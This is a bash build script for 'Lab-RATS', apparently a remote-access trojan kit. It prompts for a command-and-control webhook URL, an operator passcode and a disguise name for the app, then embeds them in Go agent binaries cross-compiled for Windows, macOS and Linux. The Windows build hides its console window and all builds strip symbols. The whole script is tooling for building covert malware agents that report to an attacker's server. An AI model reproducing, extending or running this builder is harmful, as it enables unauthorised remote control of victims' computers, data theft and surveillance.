#!/bin/bash

#################################################
#                   Lab-RATS                    #
#                                               #
#      Desktop Agent Builder - Linux/Mac        #
#                v1.6.0 Hardened                #
#                                               #
#             Developed by: K4N3CO              #
#################################################

# Colors for output
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
PURPLE='\033[0;35m'
CYAN='\033[0;36m'
WHITE='\033[1;37m'
NC='\033[0m' # No Color

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
PROJECT_DIR="$(dirname "$SCRIPT_DIR")"
CONFIG_FILE="$SCRIPT_DIR/.build_config.txt"
LOCAL_PROPS="$PROJECT_DIR/local.properties"

# Default Values
DEFAULT_URL="https://your-c2-server.onrender.com"
DEFAULT_PASS="admin1337"
DEFAULT_NAME="labrats-agent"

# Load project-wide local.properties defaults if available
if [ -f "$LOCAL_PROPS" ]; then
    PROP_URL=$(grep "^WEBHOOK_URL=" "$LOCAL_PROPS" | cut -d'=' -f2- | tr -d '\r' || true)
    PROP_PASS=$(grep "^C2_PASSWORD=" "$LOCAL_PROPS" | cut -d'=' -f2- | tr -d '\r' || true)
    if [ -n "$PROP_URL" ] && [ "$PROP_URL" != "https://your-c2-server.onrender.com" ]; then DEFAULT_URL="$PROP_URL"; fi
    if [ -n "$PROP_PASS" ]; then DEFAULT_PASS="$PROP_PASS"; fi
fi

# Load saved build preferences if available
if [ -f "$CONFIG_FILE" ]; then
    SAVED_URL=$(grep "^C2_URL=" "$CONFIG_FILE" | cut -d'=' -f2- || true)
    SAVED_PASS=$(grep "^C2_PASS=" "$CONFIG_FILE" | cut -d'=' -f2- || true)
    SAVED_NAME=$(grep "^AGENT_NAME=" "$CONFIG_FILE" | cut -d'=' -f2- || true)
    if [ -n "$SAVED_URL" ] && [ "$SAVED_URL" != "http://localhost:3000" ]; then DEFAULT_URL="$SAVED_URL"; fi
    if [ -n "$SAVED_PASS" ]; then DEFAULT_PASS="$SAVED_PASS"; fi
    if [ -n "$SAVED_NAME" ]; then DEFAULT_NAME="$SAVED_NAME"; fi
fi

print_banner() {
    clear 2>/dev/null || true
    echo -e "${CYAN}"
    cat << 'EOF'
 ┌───────────────────────────────────────────────────────────────────────┐
 │                      _                       __                       │
 │                    /    \                 /      \                    │
 │                   /      \              /          \                  │
 │                  |       |Oo          o|            |                 │
 │                  \    \  |OOOo......oOO|   /        |                 │
 │                   \    \\OOOOOOOOOOOOOOO\//        /                  │
 │                     \ _o\OOOOOOOOOOOOOOOO//. ___ /                    │
 │                       OOOOOOOOOOOOOOOOOOOOOOOo.                       │
 │                      OO'* `OOOOOOOOOO'*  `OOOOO                       │
 │                      OO.   OOOOOOOOO'    .OOOOO                       │
 │                      OOOooOOOOOOOOOooooOOOOOO'                        │
 │                       "OOOOOOOOOOOOOOOOOOOO"                          │
 │                --------`OOOOOOOOOOOOOOOO"---------                    │
 │                          "OOOOOOOOOOO"_                               │
 │                             (____)                                    │
 │                                                                       │
 │    ██╗      █████╗ ██████╗         ██████╗  █████╗ ████████╗██████╗   │
 │    ██║     ██╔══██╗██╔══██╗        ██╔══██╗██╔══██╗╚══██╔══╝██╔═══╝   │
 │    ██║     ███████║██████╔╝ █████╗ ██████╔╝███████║   ██║   ██████╗   │
 │    ██║     ██╔══██║██╔══██╗ ╚════╝ ██╔══██╗██╔══██║   ██║   ╚════█║   │
 │    ███████╗██║  ██║██████╔╝        ██║  ██║██║  ██║   ██║   ██████║   │
 │    ╚══════╝╚═╝  ╚═╝╚═════╝         ╚═╝  ╚═╝╚═╝  ╚═╝   ╚═╝   ╚═════╝   │
 │                                                                       │
 │     ---------> Desktop Agent Builder | v1.6.0 Hardened <---------     │
 │                                                                       │
 │ The one's who MIND don't matter... The one's who MATTER don't mind... │
 │                         DEVELOPED BY K4N3CO                           │
 │                               © 2026                                  │
 └───────────────────────────────────────────────────────────────────────┘
EOF
    echo -e "${NC}"
}

print_banner

# Determine parameters (CLI arguments take priority; otherwise prompt interactively)
if [ -n "$1" ]; then
    C2_URL="$1"
    C2_PASS="${2:-$DEFAULT_PASS}"
    AGENT_NAME="${3:-$DEFAULT_NAME}"
    TARGET_PLATFORM="all"
else
    echo -e "${CYAN}[*] Desktop Agent Configuration${NC}"
    echo ""

    # 1. Custom App / Executable Name
    read -p "    Enter Custom Agent / App Name [$DEFAULT_NAME]: " IN_NAME
    AGENT_NAME=${IN_NAME:-$DEFAULT_NAME}

    # 2. C2 Server Webhook URL
    read -p "    Enter C2 Webhook URL [$DEFAULT_URL]: " IN_URL
    C2_URL=${IN_URL:-$DEFAULT_URL}

    # 3. C2 Operator Passcode
    read -p "    Enter C2 Operator Passcode [$DEFAULT_PASS]: " IN_PASS
    C2_PASS=${IN_PASS:-$DEFAULT_PASS}

    # 4. Target Operating System Selection
    echo ""
    echo -e "${CYAN}[*] Select Target Operating System:${NC}"
    echo -e "    1. All Platforms (Windows / macOS ARM64 / macOS Intel / Linux)"
    echo -e "    2. Windows x64 (.exe)"
    echo -e "    3. macOS ARM64 (Apple Silicon M1/M2/M3/M4)"
    echo -e "    4. macOS Intel (x86_64)"
    echo -e "    5. Linux x64"
    read -p "    Choice (Default 1): " OS_CHOICE
    OS_CHOICE=${OS_CHOICE:-1}

    case "$OS_CHOICE" in
        2) TARGET_PLATFORM="windows" ;;
        3) TARGET_PLATFORM="mac-arm64" ;;
        4) TARGET_PLATFORM="mac-intel" ;;
        5) TARGET_PLATFORM="linux" ;;
        *) TARGET_PLATFORM="all" ;;
    esac
fi

C2_URL=$(echo "$C2_URL" | sed 's/\/*$//')

# Save configuration for future builds
cat << EOF > "$CONFIG_FILE"
C2_URL=$C2_URL
C2_PASS=$C2_PASS
AGENT_NAME=$AGENT_NAME
EOF

SAFE_NAME=$(echo "$AGENT_NAME" | tr ' ' '_')

# Ensure output dist directory exists
mkdir -p "$SCRIPT_DIR/dist"

echo ""
echo -e "${CYAN}─────────────────────────────────────────────────────────────────${NC}"
echo -e "${GREEN}[+] Baking C2 Webhook into Binary   : ${C2_URL}${NC}"
echo -e "${GREEN}[+] Baking C2 Passcode into Binary  : ${C2_PASS}${NC}"
echo -e "${GREEN}[+] Baking Custom App Name          : ${AGENT_NAME}${NC}"
echo -e "${CYAN}─────────────────────────────────────────────────────────────────${NC}"

compile_win() {
    echo -e "${YELLOW}[1/4] Compiling Windows x64 binary...${NC}"
    GOOS=windows GOARCH=amd64 go build -ldflags="-H windowsgui -s -w -X main.c2ServerURL=${C2_URL} -X main.c2Passcode=${C2_PASS} -X main.appName=${SAFE_NAME}" -o "dist/${SAFE_NAME}.exe" .
}

compile_mac_arm() {
    echo -e "${YELLOW}[2/4] Compiling macOS ARM64 binary...${NC}"
    GOOS=darwin GOARCH=arm64 go build -ldflags="-s -w -X main.c2ServerURL=${C2_URL} -X main.c2Passcode=${C2_PASS} -X main.appName=${SAFE_NAME}" -o "dist/${SAFE_NAME}" .
}

compile_mac_intel() {
    echo -e "${YELLOW}[3/4] Compiling macOS x64 binary...${NC}"
    GOOS=darwin GOARCH=amd64 go build -ldflags="-s -w -X main.c2ServerURL=${C2_URL} -X main.c2Passcode=${C2_PASS} -X main.appName=${SAFE_NAME}" -o "dist/${SAFE_NAME}_mac_intel" .
}

compile_linux() {
    echo -e "${YELLOW}[4/4] Compiling Linux x64 binary...${NC}"
    GOOS=linux GOARCH=amd64 go build -ldflags="-s -w -X main.c2ServerURL=${C2_URL} -X main.c2Passcode=${C2_PASS} -X main.appName=${SAFE_NAME}" -o "dist/${SAFE_NAME}_linux_x64" .
}

case "$TARGET_PLATFORM" in
    windows) compile_win ;;
    mac-arm64) compile_mac_arm ;;
    mac-intel) compile_mac_intel ;;
    linux) compile_linux ;;
    *)
        compile_win
        compile_mac_arm
        compile_mac_intel
        compile_linux
        ;;
esac

echo -e "${CYAN}─────────────────────────────────────────────────────────────────${NC}"
echo -e "${GREEN}[✓] SUCCESS: Desktop Agent Binaries Ready in desktop-agent/dist/:${NC}"
ls -lh "$SCRIPT_DIR/dist/"
echo -e "${CYAN}─────────────────────────────────────────────────────────────────${NC}"
